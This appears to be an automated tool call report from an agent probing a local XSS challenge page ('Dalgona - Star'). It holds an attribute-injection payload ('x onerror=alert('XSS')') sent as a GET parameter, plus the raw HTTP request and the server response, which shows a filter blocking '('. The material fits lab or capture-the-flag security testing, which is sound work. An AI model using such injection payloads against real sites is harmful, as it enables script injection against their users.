# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: test_attribute_injection_no_qu
- **Call ID**: 3EfPJjOeeR8WiguOsKEFuw6yaAH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=x onerror=alert('XSS')
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32866/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32866/page)
[info] request packet (212 bytes):
GET /page?name=x+onerror%3Dalert%28%27XSS%27%29 HTTP/1.1
Host: 127.0.0.1:32866
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32866 is open
[info] dns: 172ns, connect: 627.399µs, server: 4.634238ms, total: 6.179638ms
[info] response: HTTP/1.0 200 OK (body size: 817)
[info] request packet [size:212] saved to /home/djx/yakit-projects/temp/http-request-3276168280.txt
[info] response packet [size:972] saved to /home/djx/yakit-projects/temp/http-response-1419171376.txt
[info] response packet (972 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:49:40 GMT
Content-Length: 817


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '('</div>
                    
                    <input type=text name=name placeholder="Enter your name..." ><img src="">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
